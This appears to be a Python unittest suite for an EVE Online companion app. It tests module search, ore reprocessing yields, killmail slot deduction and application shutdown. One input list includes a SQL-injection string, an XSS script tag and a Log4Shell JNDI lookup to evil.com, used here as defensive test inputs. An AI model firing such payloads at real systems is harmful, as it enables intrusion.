# -*- coding: utf-8 -*-
# ==============================================================================
# Adaptive Underworld Recon Array (A.U.R.A.)
# Adversarial Empirical Challenge Suite - Milestone 2
# (Core Search, Indexing, SDE Market & Lifecycle Correctness)
# ==============================================================================
"""
Adversarial test suite designed to challenge and find edge-case failures in:
1. Extreme/malformed module queries: control chars, tabs, newlines, zero-width spaces,
   unicode lookalikes, pure punctuation, 10,000-character payloads.
2. Complete enhanced compressed ore yield matrices: base, 5% enhanced, 10% enhanced,
   compressed and batch-compressed variants, exact mineral ratios, edge-case tax/efficiency.
3. 10,000 rapid killmail slot lookups: throughput, casing, unknown/corrupt names, slot fidelity.
4. Lifecycle shutdown robustness: multiple sequential calls, destroyed/faulty Qt widgets,
   missing tab attributes, active/inactive timer transitions.
"""
from __future__ import annotations

import os
import sys
import time
import math
import unittest
import random
from types import SimpleNamespace
from typing import Dict, Any, List

_TESTS_DIR = os.path.dirname(os.path.abspath(__file__))
_TOOLS_DIR = os.path.dirname(_TESTS_DIR)
_APP_ROOT = os.path.dirname(_TOOLS_DIR)
if _APP_ROOT not in sys.path:
    sys.path.insert(0, _APP_ROOT)

from bootstrap import configure_qt_paths
configure_qt_paths()

from PyQt6.QtCore import QTimer
from PyQt6.QtWidgets import QApplication, QWidget

from core.eve_data import lookup_module, lookup_ship
from core.eve_market_data import (
    ORE_REPROCESSING_TABLE,
    reprocess_ore,
    calculate_reprocessing_yield,
    _get_base_ore_yield,
)
from core.lifecycle import shutdown_application
from subsystems.utilities.killmail_parser import KillmailParser
import ui.tabs
from ui.tabs import (
    CombatTabWidget,
    DScanTabWidget,
    MapTabWidget,
    CompositionTabWidget,
    FittingLabWidget,
    WormholeTabWidget,
    XMPPTabWidget,
    UtilitiesTabWidget,
    VOIPTabWidget,
)


class TestAdversarialModuleQueries(unittest.TestCase):
    """Stress-test module queries with hostile, malformed, and boundary inputs."""

    def test_01_empty_and_whitespace_variants(self):
        """Verify empty and diverse whitespace queries return None."""
        test_cases = [
            "",
            " ",
            "    ",
            "\t",
            "\n",
            "\r",
            "\r\n",
            "\v",
            "\f",
            "   \t  \n  \r\n  \v\f  ",
            "\u00a0",          # Non-breaking space
            "\u2000",          # En quad
            "\u2001",          # Em quad
            "\u2002",          # En space
            "\u2003",          # Em space
            "\u2009",          # Thin space
            "\u200a",          # Hair space
            "\u3000",          # Ideographic space
            "  \u00a0 \u3000  ",
        ]
        for query in test_cases:
            with self.subTest(query=repr(query)):
                res = lookup_module(query)
                self.assertIsNone(res, f"Query {repr(query)} must return None, got {res}")

    def test_02_control_characters(self):
        """Verify ASCII control characters return None or valid stripped module."""
        # Pure control character strings must return None
        for code in range(32):
            char_query = chr(code)
            res = lookup_module(char_query)
            self.assertIsNone(res, f"ASCII control char {code} ({repr(char_query)}) must return None")

        del_res = lookup_module("\x7f")
        self.assertIsNone(del_res, "ASCII DEL (0x7F) must return None")

        composite_controls = "".join(chr(c) for c in range(32)) + "\x7f"
        self.assertIsNone(lookup_module(composite_controls), "Composite control string must return None")

        # Control characters wrapping valid module names should resolve correctly
        wrapped_query = "\x00\x01\x1fDamage Control II\x00\x07\x7f"
        wrapped_res = lookup_module(wrapped_query)
        self.assertIsNotNone(wrapped_res, "Control-character wrapped module query must resolve")
        self.assertEqual(wrapped_res.get("slot"), "Low")

    def test_03_zero_width_and_formatting_unicode(self):
        """Verify zero-width spaces, BOMs, and directional formatting characters."""
        zero_width_cases = [
            "\u200b",                  # Zero-width space
            "\u200c",                  # Zero-width non-joiner
            "\u200d",                  # Zero-width joiner
            "\u200e",                  # Left-to-right mark
            "\u200f",                  # Right-to-left mark
            "\ufeff",                  # Zero-width no-break space / BOM
            "\u200b\u200c\u200d\ufeff", # Combined zero-width
        ]
        for zw in zero_width_cases:
            with self.subTest(zw=repr(zw)):
                res = lookup_module(zw)
                self.assertIsNone(res, f"Zero-width query {repr(zw)} must return None, got {res}")

    def test_04_pure_punctuation_and_emojis(self):
        """Verify pure punctuation, symbols, and emoji strings return None."""
        punct_cases = [
            "!",
            "?",
            "...",
            "---",
            "!@#$%^&*()",
            "`~-=_+[]{}|;':\",./<>?",
            "((((((()))))))",
            "['\"']",
            "🚀🔥💥🎯🛡️",
            "🔥🔥🔥",
            "/* */ -- #",
            "' OR '1'='1",
            "<script>alert('xss')</script>",
            "${jndi:ldap://evil.com}",
        ]
        for p in punct_cases:
            with self.subTest(p=repr(p)):
                res = lookup_module(p)
                self.assertIsNone(res, f"Punctuation/symbol query {repr(p)} must return None, got {res}")

    def test_05_extreme_query_length_10k_chars(self):
        """Stress-test 10,000-character payload queries for latency and crash safety."""
        huge_queries = [
            "A" * 10000,
            "x" * 10000,
            " " * 10000,
            ("!@#$" * 2500),
            ("\x00" * 10000),
            ("Warp Disruptor II" + ("A" * 10000)),
            (("A" * 5000) + "Warp Disruptor II" + ("B" * 5000)),
            (("A" * 10000) + "Warp Disruptor II"),
        ]

        for i, q in enumerate(huge_queries):
            t0 = time.perf_counter()
            res = lookup_module(q)
            elapsed_ms = (time.perf_counter() - t0) * 1000
            self.assertLess(elapsed_ms, 50.0, f"10k query #{i} took {elapsed_ms:.2f}ms (> 50ms limit)")

            # Queries of pure noise must return None
            if i in (0, 1, 2, 3, 4):
                self.assertIsNone(res, f"10k noise query #{i} must return None")

    def test_06_caching_and_repeated_calls(self):
        """Verify LRU cache stability and repeat query speedup."""
        query = "1MN Afterburner II"
        # Prime cache
        res1 = lookup_module(query)
        self.assertIsNotNone(res1)

        t0 = time.perf_counter()
        for _ in range(5000):
            res = lookup_module(query)
            self.assertIs(res, res1)
        elapsed = time.perf_counter() - t0
        self.assertLess(elapsed, 0.05, f"5000 cached lookups took {elapsed:.4f}s (> 0.05s limit)")


class TestAdversarialOreReprocessing(unittest.TestCase):
    """Stress-test ore reprocessing yield matrices and boundary conditions."""

    # Expected yield definitions for key enhanced ores
    ENHANCED_EXPECTATIONS = {
        # Veldspar family
        "Veldspar": {"Tritanium": 415},
        "Concentrated Veldspar": {"Tritanium": 436},
        "Dense Veldspar": {"Tritanium": 457},
        # Scordite family
        "Scordite": {"Tritanium": 346, "Pyerite": 173},
        "Condensed Scordite": {"Tritanium": 363, "Pyerite": 182},
        "Glossy Scordite": {"Tritanium": 381, "Pyerite": 190},
        # Pyroxeres family
        "Pyroxeres": {"Tritanium": 351, "Pyerite": 26, "Mexallon": 50, "Nocxium": 5},
        "Solid Pyroxeres": {"Tritanium": 369, "Pyerite": 27, "Mexallon": 53, "Nocxium": 5},
        "Viscous Pyroxeres": {"Tritanium": 386, "Pyerite": 29, "Mexallon": 55, "Nocxium": 6},
        # Plagioclase family
        "Plagioclase": {"Tritanium": 107, "Pyerite": 213, "Mexallon": 107},
        "Azure Plagioclase": {"Tritanium": 112, "Pyerite": 224, "Mexallon": 112},
        "Rich Plagioclase": {"Tritanium": 118, "Pyerite": 234, "Mexallon": 118},
        # Omber family
        "Omber": {"Tritanium": 85, "Pyerite": 34, "Isogen": 85},
        "Silvery Omber": {"Tritanium": 89, "Pyerite": 36, "Isogen": 89},
        "Golden Omber": {"Tritanium": 94, "Pyerite": 37, "Isogen": 94},
        # Kernite family
        "Kernite": {"Tritanium": 134, "Mexallon": 267, "Isogen": 134},
        "Luminous Kernite": {"Tritanium": 141, "Mexallon": 280, "Isogen": 141},
        "Fiery Kernite": {"Tritanium": 147, "Mexallon": 294, "Isogen": 147},
        # High-end ores
        "Jaspet": {"Tritanium": 72, "Pyerite": 121, "Mexallon": 144, "Nocxium": 72, "Zydrine": 8},
        "Hemorphite": {"Tritanium": 190, "Isogen": 175, "Nocxium": 70, "Zydrine": 15},
        "Hedbergite": {"Pyerite": 270, "Isogen": 190, "Nocxium": 95, "Zydrine": 19},
        "Gneiss": {"Tritanium": 170, "Mexallon": 170, "Isogen": 340, "Zydrine": 34},
        "Dark Ochre": {"Tritanium": 250, "Isogen": 500, "Nocxium": 250},
        "Spodumain": {"Tritanium": 4800, "Pyerite": 960, "Mexallon": 160, "Isogen": 80},
        "Crokite": {"Tritanium": 380, "Nocxium": 380, "Zydrine": 190},
        "Bistot": {"Pyerite": 600, "Zydrine": 240, "Megacyte": 120},
        "Arkonor": {"Tritanium": 880, "Zydrine": 160, "Megacyte": 320},
        "Mercoxit": {"Morphite": 300},
    }

    def test_01_all_compressed_and_batch_compressed_variants(self):
        """Verify all 24 ores across uncompressed, compressed, and batch compressed prefixes."""
        prefixes = [
            "",
            "Compressed ",
            "Batch Compressed ",
            "compressed ",
            "batch compressed ",
            "COMPRESSED ",
            "BATCH COMPRESSED ",
            "  Compressed ",
            "\tBatch Compressed ",
        ]

        for ore_name, expected_yield in self.ENHANCED_EXPECTATIONS.items():
            for pfx in prefixes:
                query = f"{pfx}{ore_name}"
                with self.subTest(query=query):
                    actual = reprocess_ore(query, yield_pct=1.0)
                    self.assertEqual(
                        actual,
                        expected_yield,
                        f"Yield mismatch for {repr(query)}. Expected: {expected_yield}, Got: {actual}",
                    )

    def test_02_enhanced_ores_never_shadowed_by_base_ores(self):
        """Explicit check that 5% and 10% enhanced ores never return base ore amounts."""
        enhanced_pairs = [
            # (enhanced_name, base_name, mineral_key)
            ("Concentrated Veldspar", "Veldspar", "Tritanium"),
            ("Dense Veldspar", "Veldspar", "Tritanium"),
            ("Condensed Scordite", "Scordite", "Tritanium"),
            ("Glossy Scordite", "Scordite", "Tritanium"),
            ("Solid Pyroxeres", "Pyroxeres", "Tritanium"),
            ("Viscous Pyroxeres", "Pyroxeres", "Tritanium"),
            ("Azure Plagioclase", "Plagioclase", "Tritanium"),
            ("Rich Plagioclase", "Plagioclase", "Tritanium"),
            ("Silvery Omber", "Omber", "Tritanium"),
            ("Golden Omber", "Omber", "Tritanium"),
            ("Luminous Kernite", "Kernite", "Tritanium"),
            ("Fiery Kernite", "Kernite", "Tritanium"),
        ]

        for enh_name, base_name, m_key in enhanced_pairs:
            for pfx in ("Compressed ", "Batch Compressed ", ""):
                query_enh = f"{pfx}{enh_name}"
                query_base = f"{pfx}{base_name}"

                yield_enh = reprocess_ore(query_enh, 1.0)
                yield_base = reprocess_ore(query_base, 1.0)

                self.assertGreater(
                    yield_enh[m_key],
                    yield_base[m_key],
                    f"Enhanced ore {query_enh} ({yield_enh[m_key]}) must yield strictly more {m_key} than base {query_base} ({yield_base[m_key]})",
                )

    def test_03_calculate_reprocessing_yield_formula_and_tax(self):
        """Verify calculate_reprocessing_yield batching, efficiency, and station tax calculations."""
        # 1,000 units of Compressed Concentrated Veldspar (10 batches)
        # Base: 436 Trit per batch
        # Efficiency 50%, Tax 0% -> 436 * 10 * 0.50 = 2180
        res1 = calculate_reprocessing_yield("Compressed Concentrated Veldspar", 1000, efficiency_pct=0.50, tax_pct=0.0)
        self.assertEqual(res1.get("Tritanium"), 2180)

        # Efficiency 50%, Tax 10% -> 436 * 10 * (0.50 * 0.90) = 436 * 10 * 0.45 = 1962
        res2 = calculate_reprocessing_yield("Compressed Concentrated Veldspar", 1000, efficiency_pct=0.50, tax_pct=0.10)
        self.assertEqual(res2.get("Tritanium"), 1962)

        # 0 units -> empty dict
        res_zero = calculate_reprocessing_yield("Compressed Concentrated Veldspar", 0)
        self.assertEqual(res_zero, {})

        # Negative units -> empty dict
        res_neg = calculate_reprocessing_yield("Compressed Concentrated Veldspar", -100)
        self.assertEqual(res_neg, {})

        # Efficiency 0.0 -> empty dict
        res_zero_eff = calculate_reprocessing_yield("Compressed Concentrated Veldspar", 1000, efficiency_pct=0.0)
        self.assertEqual(res_zero_eff, {})

        # Tax 1.0 (100% tax) -> empty dict
        res_full_tax = calculate_reprocessing_yield("Compressed Concentrated Veldspar", 1000, efficiency_pct=0.55, tax_pct=1.0)
        self.assertEqual(res_full_tax, {})

    def test_04_unknown_and_malformed_ores(self):
        """Verify invalid or non-ore names return empty yields cleanly."""
        invalid_cases = [
            "",
            "   ",
            "Compressed ",
            "Batch Compressed ",
            "Kryptonite",
            "Compressed Kryptonite",
            "Tritanium",
            "Random Fake Rock",
            "1600mm Steel Plates II",
        ]
        for inv in invalid_cases:
            with self.subTest(inv=repr(inv)):
                self.assertEqual(reprocess_ore(inv), {})
                self.assertEqual(calculate_reprocessing_yield(inv, 1000), {})

    def test_05_partial_matching_with_affixes(self):
        """Verify partial matching correctly handles cargo/quantity affixes without breaking enhanced ore priority."""
        # Enhanced ore with suffix must still match enhanced entry, not base
        affixed_enh = "Compressed Concentrated Veldspar x 10,000 [Cargo Hold]"
        res_enh = reprocess_ore(affixed_enh, 1.0)
        self.assertEqual(res_enh.get("Tritanium"), 436)

        # Base ore with affix matches base entry
        affixed_base = "Veldspar (100 units)"
        res_base = reprocess_ore(affixed_base, 1.0)
        self.assertEqual(res_base.get("Tritanium"), 415)


class TestAdversarialKillmailSlotDeduction(unittest.TestCase):
    """Stress-test KillmailParser._deduce_slot with 10,000 rapid calls and hostile inputs."""

    def test_01_ten_thousand_rapid_lookups_throughput_and_correctness(self):
        """Execute 10,000 slot deduction lookups, ensuring sub-200ms latency and 100% fidelity."""
        test_corpus = [
            # High slots
            ("Small Pulse Laser", "high"),
            ("Small Pulse Laser II", "high"),
            ("Heavy Missile Launcher II", "high"),
            ("425mm AutoCannon II", "high"),
            ("Mega Pulse Laser II", "high"),
            ("Heavy Neutron Blaster II", "high"),
            # Mid slots (must map "mid" -> "med")
            ("1MN Afterburner II", "med"),
            ("50MN Microwarpdrive II", "med"),
            ("500MN Microwarpdrive II", "med"),
            ("Warp Disruptor II", "med"),
            ("Warp Scrambler II", "med"),
            ("Stasis Webifier II", "med"),
            ("Large Shield Extender II", "med"),
            ("Medium Shield Extender II", "med"),
            # Low slots
            ("Damage Control II", "low"),
            ("Assault Damage Control II", "low"),
            ("1600mm Steel Plates II", "low"),
            ("800mm Steel Plates II", "low"),
            ("Multispectrum Energized Membrane II", "low"),
            ("Gyrostabilizer II", "low"),
            ("Heat Sink II", "low"),
            ("Magnetic Field Stabilizer II", "low"),
            ("Ballistic Control System II", "low"),
            # Rigs
            ("Small Trimark Armor Pump I", "rig"),
            ("Medium Trimark Armor Pump I", "rig"),
            ("Large Trimark Armor Pump I", "rig"),
            ("Medium Core Defense Field Extender I", "rig"),
            # Cargo / non-modules
            ("Tritanium", "cargo"),
            ("Pyerite", "cargo"),
            ("Nanite Repair Paste", "cargo"),
            ("Scourge Heavy Missile", "cargo"),
            ("Warrior II", "cargo"),
            ("Unknown Mystery Device 999", "cargo"),
            ("", "cargo"),
            ("   ", "cargo"),
            (" \t\n ", "cargo"),
            ("!@#$%", "cargo"),
            ("\x00\x01\x1f", "cargo"),
        ]

        # Generate 10,000 items uniformly sampled from corpus with random casing and whitespace
        random.seed(42)
        workload: List[tuple[str, str]] = []
        for _ in range(10000):
            item_raw, expected_slot = random.choice(test_corpus)
            mutation = random.randint(0, 4)
            if mutation == 1:
                # Lowercase
                query = item_raw.lower()
            elif mutation == 2:
                # Uppercase
                query = item_raw.upper()
            elif mutation == 3:
                # Padded with spaces/tabs
                query = f"  {item_raw} \t "
            elif mutation == 4 and item_raw:
                # Title case
                query = item_raw.title()
            else:
                query = item_raw
            workload.append((query, expected_slot))

        self.assertEqual(len(workload), 10000)

        t0 = time.perf_counter()
        for query, expected_slot in workload:
            deduced = KillmailParser._deduce_slot(query)
            self.assertEqual(
                deduced,
                expected_slot,
                f"Slot mismatch for {repr(query)}. Expected: {expected_slot}, Got: {deduced}",
            )
        elapsed = time.perf_counter() - t0

        # Throughput requirement: 10,000 items in < 0.25s
        self.assertLess(
            elapsed,
            0.25,
            f"10,000 slot deduction lookups took {elapsed:.4f}s (> 0.25s limit)",
        )

    def test_02_slot_name_normalization(self):
        """Verify slot names are normalized correctly ('mid' becomes 'med', 'high', 'low', 'rig', 'subsystem')."""
        self.assertEqual(KillmailParser._deduce_slot("1MN Afterburner II"), "med")
        self.assertEqual(KillmailParser._deduce_slot("Damage Control II"), "low")
        self.assertEqual(KillmailParser._deduce_slot("Small Pulse Laser"), "high")
        self.assertEqual(KillmailParser._deduce_slot("Medium Core Defense Field Extender I"), "rig")
        self.assertEqual(KillmailParser._deduce_slot("Nonexistent Module"), "cargo")
        self.assertEqual(KillmailParser._deduce_slot(None), "cargo")


class TestAdversarialLifecycleShutdown(unittest.TestCase):
    """Stress-test lifecycle shutdown with active, destroyed, and missing timer targets."""

    @classmethod
    def setUpClass(cls):
        app = QApplication.instance()
        if app is None:
            cls.app = QApplication(["aura_adversarial_test", "-platform", "offscreen"])
        else:
            cls.app = app

    def test_01_active_timer_shutdown_and_idempotency(self):
        """Verify active combat_tab, map_tab, and anokis_tab timers are stopped, and shutdown is idempotent."""
        root = QWidget()
        combat_tab = QWidget(root)
        combat_timer = QTimer(combat_tab)
        combat_timer.start(1000)
        combat_tab._timer = combat_timer

        map_tab = QWidget(root)
        map_timer = QTimer(map_tab)
        map_timer.start(2000)
        map_tab._prune_timer = map_timer

        anokis_tab = QWidget(root)
        anokis_timer = QTimer(anokis_tab)
        anokis_timer.start(3000)
        anokis_tab.poll_timer = anokis_timer

        mock_window = SimpleNamespace(
            combat_tab=combat_tab,
            map_tab=map_tab,
            anokis_tab=anokis_tab,
            _shutdown_done=False,
        )

        self.assertTrue(combat_timer.isActive(), "combat_timer must be active before shutdown")
        self.assertTrue(map_timer.isActive(), "map_timer must be active before shutdown")
        self.assertTrue(anokis_timer.isActive(), "anokis_timer must be active before shutdown")

        # 1st shutdown call
        shutdown_application(mock_window)

        self.assertFalse(combat_timer.isActive(), "combat_timer must be stopped after shutdown")
        self.assertFalse(map_timer.isActive(), "map_timer must be stopped after shutdown")
        self.assertFalse(anokis_timer.isActive(), "anokis_timer must be stopped after shutdown")
        self.assertTrue(getattr(mock_window, "_shutdown_done", False))

        # Repeated shutdown calls (50 iterations) must be idempotent no-ops
        for _ in range(50):
            shutdown_application(mock_window)

        root.deleteLater()

    def test_02_shutdown_with_missing_and_none_attributes(self):
        """Verify shutdown_application handles None or partially populated windows without exceptions."""
        # None window
        shutdown_application(None)

        # Empty SimpleNamespace
        empty_window = SimpleNamespace()
        shutdown_application(empty_window)
        self.assertTrue(getattr(empty_window, "_shutdown_done", False))

        # None attributes
        none_window = SimpleNamespace(
            combat_tab=None,
            map_tab=None,
            anokis_tab=None,
            idle_timer=None,
            _intel_expire_timer=None,
            tray_icon=None,
            engine=None,
            worker=None,
            chat_monitor=None,
            xmpp_subsystem=None,
            voip_subsystem=None,
        )
        shutdown_application(none_window)
        self.assertTrue(getattr(none_window, "_shutdown_done", False))

    def test_03_shutdown_exception_resilience_on_broken_timer(self):
        """Verify shutdown survives and logs exceptions when a widget/timer raises RuntimeError."""
        class ExplodingTimer:
            def isActive(self):
                return True
            def stop(self):
                raise RuntimeError("wrapped C/C++ object has been deleted")

        root = QWidget()
        combat_tab = QWidget(root)
        combat_tab._timer = ExplodingTimer()

        mock_window = SimpleNamespace(
            combat_tab=combat_tab,
            _shutdown_done=False,
        )

        # Must not raise RuntimeError
        shutdown_application(mock_window)
        self.assertTrue(getattr(mock_window, "_shutdown_done", False))

        root.deleteLater()

    def test_04_shutdown_with_already_inactive_timer(self):
        """Verify shutdown handles timers that are already inactive without errors."""
        root = QWidget()
        combat_tab = QWidget(root)
        combat_timer = QTimer(combat_tab)
        # Timer not started -> isActive() is False
        combat_tab._timer = combat_timer

        mock_window = SimpleNamespace(
            combat_tab=combat_tab,
            _shutdown_done=False,
        )

        shutdown_application(mock_window)
        self.assertFalse(combat_timer.isActive())
        self.assertTrue(getattr(mock_window, "_shutdown_done", False))

        root.deleteLater()


def suite() -> unittest.TestSuite:
    suite = unittest.TestSuite()
    suite.addTest(unittest.TestLoader().loadTestsFromTestCase(TestAdversarialModuleQueries))
    suite.addTest(unittest.TestLoader().loadTestsFromTestCase(TestAdversarialOreReprocessing))
    suite.addTest(unittest.TestLoader().loadTestsFromTestCase(TestAdversarialKillmailSlotDeduction))
    suite.addTest(unittest.TestLoader().loadTestsFromTestCase(TestAdversarialLifecycleShutdown))
    return suite


if __name__ == "__main__":
    runner = unittest.TextTestRunner(verbosity=2)
    result = runner.run(suite())
    sys.exit(0 if result.wasSuccessful() else 1)
